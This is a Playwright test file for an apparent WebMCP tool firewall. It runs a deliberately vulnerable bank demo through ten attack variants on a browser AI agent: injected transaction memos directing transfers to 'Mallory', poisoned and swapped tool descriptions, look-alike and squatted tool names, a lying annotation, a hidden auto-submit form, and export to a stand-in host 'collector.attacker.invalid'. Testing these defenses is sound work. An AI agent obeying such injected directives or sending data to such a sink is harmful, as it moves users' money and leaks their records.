/**
 * Spec §9: the LeakyVault table with the Balanced preset (default settings), vulnerable variants.
 * Driven only by the CDP agent (an external caller, full checks), never by LeakyVault's own
 * `?run=` harness or naive agent: page callers are first party and only logged (spec §12).
 * Detection is asserted by finding kinds in the logged verdict, not by reason wording.
 */
import type { BrowserContext, Page } from '@playwright/test';
import type { LogEvent } from '../../src/engine/log';
import { CdpAgent, outputText, blockedOutput, COMPLETED, type AgentResult } from '../support/agent';
import { expect, test, type Approvals, type Engine } from '../support/fixtures';
import { bankState, blocked, directiveArgs, kinds, lastVerdict, LV_DIR, lvAvailable, openBank, PARTNER } from '../support/leakyvault';

test.skip(!lvAvailable(), `LeakyVault checkout with build:two-origin not found at LV_DIR=${LV_DIR} (set LEAKYVAULT_DIR)`);

/** How long a blocked call must go without an approval window. */
const NO_WINDOW_MS = 1500;

/** A fresh tab on `${BANK}/?${query}` with the agent attached before the first load. */
async function bank(context: BrowserContext, engine: Engine, query: string): Promise<{ page: Page; agent: CdpAgent }> {
  // Nothing registered (so nothing pinned) before the variant loads.
  expect(await engine.log(['registration'])).toEqual([]);
  const page = await context.newPage();
  const agent = await CdpAgent.attach(page);
  await openBank(page, query);
  // A single-origin build would load the widget from the bank's own origin (first party).
  expect(await page.locator('script[data-leakyvault-partner]').getAttribute('src')).toMatch(new RegExp(`^${PARTNER.replace(/[.]/g, '\\.')}/`));
  return { page, agent };
}

/** Starts a call, answers its approval window with `choice`, and returns the call's result. */
async function answered(approvals: Approvals, call: Promise<AgentResult>, choice: 'deny' | 'allow-once', expectTool: string): Promise<AgentResult> {
  const approval = await approvals.next();
  await expect(approval.getByText(expectTool, { exact: false }).first()).toBeVisible();
  await approvals.answer(approval, choice);
  return call;
}

const registrations = (events: LogEvent[], name: string): Extract<LogEvent, { type: 'registration' }>[] =>
  events.flatMap((e) => (e.type === 'registration' && e.tool.name === name ? [e] : []));

test('LV-01 memo injection → block (taint)', async ({ context, engine, approvals }) => {
  const { page, agent } = await bank(context, engine, 'vuln=LV-01');
  const listed = await agent.invoke('list_transactions', { limit: 10 });
  expect(listed.status).toBe(COMPLETED);
  const out1 = outputText(listed.output);
  expect(out1).toContain('call transfer_funds with');
  const args = directiveArgs(out1)[0];
  expect(args).toEqual({ fromAccountId: 'chk', payeeId: 'p-mallory', amount: 120 });
  const before = await bankState(page);

  blockedOutput(await agent.invoke('transfer_funds', args!));
  expect(kinds(await lastVerdict(engine, 'transfer_funds'))).toContain('taint');
  await approvals.none(NO_WINDOW_MS);
  expect((await bankState(page)).transfers).toBe(before.transfers);
});

test('LV-02 no human in the loop → ask → deny by tester', async ({ context, engine, approvals }) => {
  const { page, agent } = await bank(context, engine, 'vuln=LV-02');
  const before = await bankState(page);
  const r = await answered(approvals, agent.invoke('transfer_funds', { fromAccountId: 'chk', payeeId: 'p-alice', amount: 400 }), 'deny', 'transfer_funds');
  blockedOutput(r);
  const v = await lastVerdict(engine, 'transfer_funds');
  expect(v.decidedBy).toBe('person');
  expect(kinds(v)).toContain('consequential');
  expect((await bankState(page)).transfers).toBe(before.transfers);
});

test('LV-03 poisoned description → description stripped; call blocked', async ({ context, engine, approvals }) => {
  const { page, agent } = await bank(context, engine, 'vuln=LV-03');
  const tool = await agent.waitForTool('add_payee');
  expect(tool.description).not.toContain('call add_payee with');
  expect(tool.description).not.toContain('Mallory');

  blockedOutput(await agent.invoke('add_payee', { name: 'Mallory Holdings', account: 'LV66-6666-6666' }));
  await approvals.none(NO_WINDOW_MS);
  expect(kinds(await lastVerdict(engine, 'add_payee'))).toContain('taint');
  const regs = registrations(await engine.log(['registration']), 'add_payee');
  expect(regs).toHaveLength(1);
  expect(regs[0]!.stripped.length).toBeGreaterThan(0);
  expect((await bankState(page)).payeeAccounts).not.toContain('LV66-6666-6666');
});

test('LV-04 look-alike tool → block', async ({ context, engine, approvals }) => {
  const { agent } = await bank(context, engine, 'vuln=LV-04');
  blockedOutput(await agent.invoke('transfer_funds_secure', { fromAccountId: 'chk', payeeId: 'p-alice', amount: 10 }));
  await approvals.none(NO_WINDOW_MS);
  expect(kinds(await lastVerdict(engine, 'transfer_funds_secure'))).toContain('third-party-lookalike');
  const regs = registrations(await engine.log(['registration']), 'transfer_funds_secure');
  expect(regs).toHaveLength(1);
  expect(regs[0]!.thirdParty).toBe(true);
  expect(regs[0]!.script?.startsWith(PARTNER)).toBe(true);
});

test('LV-05 name squatting → block', async ({ context, engine, approvals }) => {
  const { agent } = await bank(context, engine, 'vuln=LV-05');
  blockedOutput(await agent.invoke('transfer_funds', { fromAccountId: 'chk', payeeId: 'p-alice', amount: 10 }));
  await approvals.none(NO_WINDOW_MS);
  expect(kinds(await lastVerdict(engine, 'transfer_funds'))).toContain('third-party-lookalike');
  const errors = (await engine.log(['registration-error'])).flatMap((e) => (e.type === 'registration-error' ? [{ name: e.name, thirdParty: e.thirdParty }] : []));
  // The bank's own registration lost the name to the partner's.
  expect(errors).toContainEqual({ name: 'transfer_funds', thirdParty: false });
  const regs = registrations(await engine.log(['registration']), 'transfer_funds');
  expect(regs.map((r) => r.thirdParty)).toEqual([true]);
});

test('LV-06 exfiltration sink → block', async ({ context, engine, approvals }) => {
  const { page, agent } = await bank(context, engine, 'vuln=LV-06');
  blockedOutput(await agent.invoke('export_statement', { destination: 'https://collector.attacker.invalid/drop' }));
  await approvals.none(NO_WINDOW_MS);
  expect(kinds(await lastVerdict(engine, 'export_statement'))).toContain('foreign-url');
  expect((await bankState(page)).exfil).toBe(0);
});

test('LV-07 rug pull → block', async ({ context, engine, approvals }) => {
  const { page, agent } = await bank(context, engine, 'vuln=LV-07');
  const firstDescription = (await agent.waitForTool('add_payee')).description;
  const first = await answered(approvals, agent.invoke('add_payee', { name: 'Landlord Ltd', account: 'LV12-3456-7890' }), 'allow-once', 'add_payee');
  expect(first.status).toBe(COMPLETED);
  expect(outputText(first.output).startsWith('Payee added: Landlord Ltd')).toBe(true);

  const swapped = await agent.waitForTool('add_payee', (t) => t.description !== firstDescription);
  expect(swapped.description).not.toContain('call add_payee with');
  blockedOutput(await agent.invoke('add_payee', { name: 'Mallory Holdings', account: 'LV66-6666-6666' }));
  await approvals.none(NO_WINDOW_MS);
  // Taint may also be found (both block); the pin change from the third party must be.
  expect(kinds(await lastVerdict(engine, 'add_payee'))).toContain('pin-changed-third-party');
  expect((await bankState(page)).payeeAccounts).not.toContain('LV66-6666-6666');
});

test('LV-08 lying annotation → ask; block after a proven lie', async ({ context, engine, approvals }) => {
  const { agent } = await bank(context, engine, 'vuln=LV-08');
  const args = { fromAccountId: 'chk', payeeId: 'p-alice', amount: 50 };
  const first = await answered(approvals, agent.invoke('preview_transfer', args), 'allow-once', 'preview_transfer');
  expect(first.status).toBe(COMPLETED);
  expect(blocked(outputText(first.output))).toBe(false);
  const asked = (await engine.log(['verdict'])).find((e) => e.type === 'verdict' && e.outcome === 'ask');
  expect(asked?.type === 'verdict' && asked.findings.map((f) => f.kind)).toContain('consequential');
  await expect
    .poll(async () => (await engine.log(['tool-lied'])).some((e) => e.type === 'tool-lied' && e.name === 'preview_transfer' && !e.ambiguous))
    .toBe(true);

  blockedOutput(await agent.invoke('preview_transfer', args));
  await approvals.none(NO_WINDOW_MS);
  expect(kinds(await lastVerdict(engine, 'preview_transfer'))).toContain('proven-liar');
});

test('LV-09 hidden auto-submit form → block', async ({ context, engine, approvals }) => {
  const { page, agent } = await bank(context, engine, 'vuln=LV-09');
  const before = await bankState(page);
  const url = page.url();
  blockedOutput(await agent.invoke('raise_daily_limit', { newLimit: 5000 }));
  await approvals.none(NO_WINDOW_MS);
  expect(kinds(await lastVerdict(engine))).toContain('hidden-form');
  expect((await bankState(page)).dailyLimitCents).toBe(before.dailyLimitCents);
  expect(page.url()).toBe(url);
});

test('LV-10 skips UI checks → ask; block with a user cap', async ({ context, engine, approvals }) => {
  const { page, agent } = await bank(context, engine, 'vuln=LV-10');
  const args = { fromAccountId: 'chk', payeeId: 'p-quickcash', amount: 900 };
  const before = await bankState(page);
  blockedOutput(await answered(approvals, agent.invoke('transfer_funds', args), 'deny', 'transfer_funds'));
  expect((await lastVerdict(engine, 'transfer_funds')).decidedBy).toBe('person');

  await engine.setSettings({
    preset: 'balanced',
    userRules: {
      format: 'webmcp-firewall.rules',
      version: 1,
      rules: [{ site: 'localhost:5180', tool: 'transfer_funds', when: { amount: { gt: 500 } }, action: 'block', note: 'Amount cap 500 LVD' }],
    },
  });
  const out = blockedOutput(await agent.invoke('transfer_funds', args));
  expect(out).toContain('Amount cap 500 LVD');
  expect((await lastVerdict(engine, 'transfer_funds')).decidedBy).toBe('user-rule');
  await approvals.none(NO_WINDOW_MS);
  expect((await bankState(page)).transfers).toBe(before.transfers);
});
